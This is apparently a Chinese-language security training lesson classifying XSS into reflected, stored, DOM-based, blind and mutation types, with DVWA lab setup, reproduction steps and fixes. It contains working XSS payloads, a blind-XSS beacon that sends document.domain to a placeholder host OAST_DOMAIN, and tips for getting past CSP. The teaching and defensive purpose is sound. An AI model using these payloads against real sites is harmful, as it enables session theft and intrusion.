XSS 分类
========================================

本节导学
----------------------------------------
本节把 XSS 拆成三种可判定的形态：反射型、存储型、DOM 型，外加一个只看得到结果的 Blind XSS。判定方法只有一条主线：看数据从哪来（source）、落在哪（sink）、由谁渲染。判对类型，才能选对复现路径，也才能说清修复该改哪一层。相关概念见 ``xss/sop``、``xss/source``、``xss/sink``。

原理
----------------------------------------
三种类型的差别不在 payload，而在数据流的形状。反射型是"来一趟走一趟"：请求带进来，响应立刻带出去，服务端只做了搬运。存储型是"先存后用"：服务端把数据写进库或文件，之后每个访问者都会读到它。DOM 型是"服务端不知情"：响应体是干净模板，前端脚本自己从浏览器里取数据再塞进危险位置。

类比寄快递：反射型是同城即送，你必须在场；存储型是投进公共信箱，谁取谁中招；DOM 型是收件人自己在家里拆箱，快递公司（服务器）从没见过里面的东西。这也解释了为什么用"响应体里有没有 payload"能一刀切开前两类与第三类。

因果链是：输入进入应用 → 是否落库（存储与否）→ 输出时是否按上下文编码 → 浏览器是否把它当代码解析 → 脚本在目标源下执行。三类 XSS 卡在链上的不同环节：反射型跳过存储，存储型在入库后才输出，DOM 型完全绕过服务端输出这一环。

分类与判断
----------------------------------------
- 反射型：payload 出现在请求参数里，也出现在本次响应体中。判据是"在响应源码里能搜到 payload，且重新请求不带 payload 时它消失"。
- 存储型：payload 提交后入库，之后访问页面不带参数也会执行。判据是"清掉 URL 参数、换个浏览器或换账号访问，仍然触发"。
- DOM 型：响应源码里搜不到 payload，但运行时 DOM 里有。判据是"查看源代码没有，开发者工具 Elements 面板里有"。
- Blind XSS：属于存储型的特例，落点在后台或运营端，攻击者本人看不到执行。判据只能靠带外收信。
- mXSS（突变型）：属于 DOM 型的变种，内容经浏览器解析、序列化、再解析后改变语义。判据是"原始字符串看着安全，插入后却可执行"。

前置知识速查
----------------------------------------
source（数据进入 JS 的位置）。判断 DOM 型时先找它：

::

    location.search   location.hash   location.href   document.URL
    document.referrer   window.name   localStorage   sessionStorage

sink（把字符串当代码或 HTML 执行的位置）。找到它才算找到落点：

::

    innerHTML   outerHTML   document.write   insertAdjacentHTML
    eval   setTimeout(字符串)   new Function   location.href=javascript:

上下文。落点不同，闭合方式不同：

::

    HTML 文本内：<script>alert(1)</script>
    属性值内：  " onmouseover="alert(1)
    JS 字符串内：';alert(1)//

DOM 重序列化。浏览器把字符串解析成节点后再序列化，可能改变转义状态，这是 mXSS 的来源。

带外收信。Blind XSS 唯一可用的观测手段，一条最小请求即可：

::

    <script>new Image().src='http://OAST_DOMAIN/hit?d='+document.domain</script>

环境准备
----------------------------------------
一套 DVWA 覆盖前三类，切难度做过滤对照：

::

    docker run -d --name dvwa -p PORT:80 vulnerables/web-dvwa
    # XSS reflected / XSS stored / XSS DOM 三个模块

一个自建的 DOM 型页面，用来练 source 与 sink 定位（存成本地 HTML 直接打开）：

::

    <div id="out"></div>
    <script>
    var s = location.hash.slice(1);
    document.getElementById("out").innerHTML = s;
    </script>

Blind XSS 需要一个带外收信服务占位 OAST_DOMAIN，用它确认"看不见的执行"。

在线对照用 PortSwigger 的 XSS 实验，每个实验都标注了类型，适合校准自己的判据。

分步实操
----------------------------------------
Step 1：反射型复现
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：提交一个标记串，确认它落在响应里，再把标记换成可执行内容。

::

    ?name=zzq123
    应看到：页面正文出现 zzq123

    ?name=<script>alert(document.domain)</script>
    应看到：弹窗显示目标域名

怎么判读：源码里 payload 保持原样、未被实体编码，且弹窗里的域名与目标一致，三条同时满足才算反射型成立。

坑：很多框架对 ``<`` 做了实体编码但漏了属性上下文，此时改用 ``" onmouseover="alert(1)`` 一类 payload。

Step 2：存储型复现
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把 payload 写进持久化字段（留言、昵称、评论），然后脱离提交请求重新访问。

::

    POST /guestbook  message=<script>alert(document.domain)</script>
    应看到：提交后页面立即弹窗；随后直接访问列表页（不带参数）仍然弹窗

怎么判读：关键是"第二次访问不带 payload 也触发"，这才是存储在服务端的证据。只有提交那一次弹窗，可能只是反射。

坑：有些页面提交后跳转回显，看起来像存储型，实际是反射；用新开浏览器无痕窗口访问列表页验证最稳。

Step 3：DOM 型定位 source 与 sink
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：在开发者工具里找"谁取了数据、谁执行了数据"。

::

    # 打开页面后，在 Console 里试
    location.hash = '<img src=x onerror=alert(1)>'
    应看到：页面容器内出现 img 节点并触发 onerror

怎么判读：用 Elements 面板确认 payload 变成了真实节点而不是文本；再用断点或搜索在源码里定位 ``innerHTML``、``document.write`` 这类 sink，与 ``location.hash`` 这类 source 对上，就是一条完整链路。

坑：``textContent`` 与 ``innerHTML`` 只差几个字符，效果天差地别；后者才执行 HTML。看到 ``textContent`` 就别再浪费时间。

Step 4：Blind XSS 验证
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把回显型 payload 换成带外型，投到后台才会渲染的字段（工单标题、User-Agent、反馈内容）。

::

    <script>new Image().src='http://OAST_DOMAIN/b?d='+encodeURIComponent(document.domain)</script>

应看到：在自己的接收端看到一条带 ``d=`` 的记录，时间点与后台人员查看工单的时间吻合。

怎么判读：收到请求即证明执行；同时记录 UA 与来源 IP，用于判断落点在哪个后台页面。

坑：后台页面常有 CSP，``new Image`` 被拦时改用 ``fetch`` 或直接把数据塞进 ``location``。

检测与修复差异
----------------------------------------
三类的修复落点不同，别用一套方案套所有：

- 反射型与存储型：修复点在服务端输出，按上下文编码（HTML 实体、属性编码、JS 转义）。存储型还要考虑历史数据清洗，否则修了入口仍有存量 payload。
- DOM 型：修复点在前端，避免把不可信数据交给 HTML sink；必须用时走 ``textContent`` 或经白名单净化。
- Blind XSS：入口在业务表单，落点在后台模板，两侧都要改；后台页面加 CSP 能显著降低成功率。
- 富文本场景不能简单编码，要用白名单净化库（如 DOMPurify），因为编辑器本身就要保留 HTML。
- 编码族要选对：HTML 实体编码只对 HTML 上下文有效，塞进 ``<script>`` 里必须换成 JS 转义。
- 通用兜底：``HttpOnly`` 降低凭证被读的收益，CSP 限制内联脚本，两者都不能替代编码。

验证与判读
----------------------------------------
确认类型的三次观察：源码里有 payload（反射/存储）、无参数访问仍触发（存储）、源码无而运行时 DOM 有（DOM）。三者互斥，落在哪一条就按哪一条处理。

失败时先查三件事：落点上下文（属性还是文本）、payload 是否被服务端改写（对比提交值与响应值）、执行是否被 CSP 拦（看控制台）。

常见坑
----------------------------------------
- 把"源码里有 payload"直接当成存储型：反射型同样满足这一条。
- 在 DOM 型里搜源码找不到 payload 就放弃：payload 只在运行时存在。
- 用 ``alert`` 判断是否执行：某些环境禁用了弹窗，改用 ``console.log`` 或带外请求。
- 忽略编码层级：URL 编码一次、HTML 实体一次，两次叠加后可能刚好绕过过滤又还原。
- 只测当前账号：存储型要在另一个账号或后台视角确认，否则可能只是本人可见。

练习
----------------------------------------
1. 在 DVWA 三个模块各完成一次复现，写下每类的判据证据。
2. 用自建页面把 ``innerHTML`` 换成 ``textContent``，观察行为差异并解释原因。
3. 在 PortSwigger 找一个 DOM XSS 实验，列出 source 与 sink 的具体函数名。
4. 构造一条 Blind XSS payload，让后台渲染时把你的标记送到接收端。
5. 综合题：目标对所有输出做了 HTML 实体编码，但页面里有一段遗留的 ``document.write(location.search)``，设计复现路径。

小结
----------------------------------------
分类看数据流：谁提供数据、谁渲染、服务端是否参与；修复跟着落点走，编码管服务端，sink 管前端。

参考链接
----------------------------------------
- `PortSwigger: Types of XSS <https://portswigger.net/web-security/cross-site-scripting>`_
- `OWASP: Types of Cross Site Scripting <https://owasp.org/www-community/Types_of_Cross-Site_Scripting>`_
- `DOM based XSS 论文与示例 <https://owasp.org/www-community/attacks/DOM_Based_XSS>`_
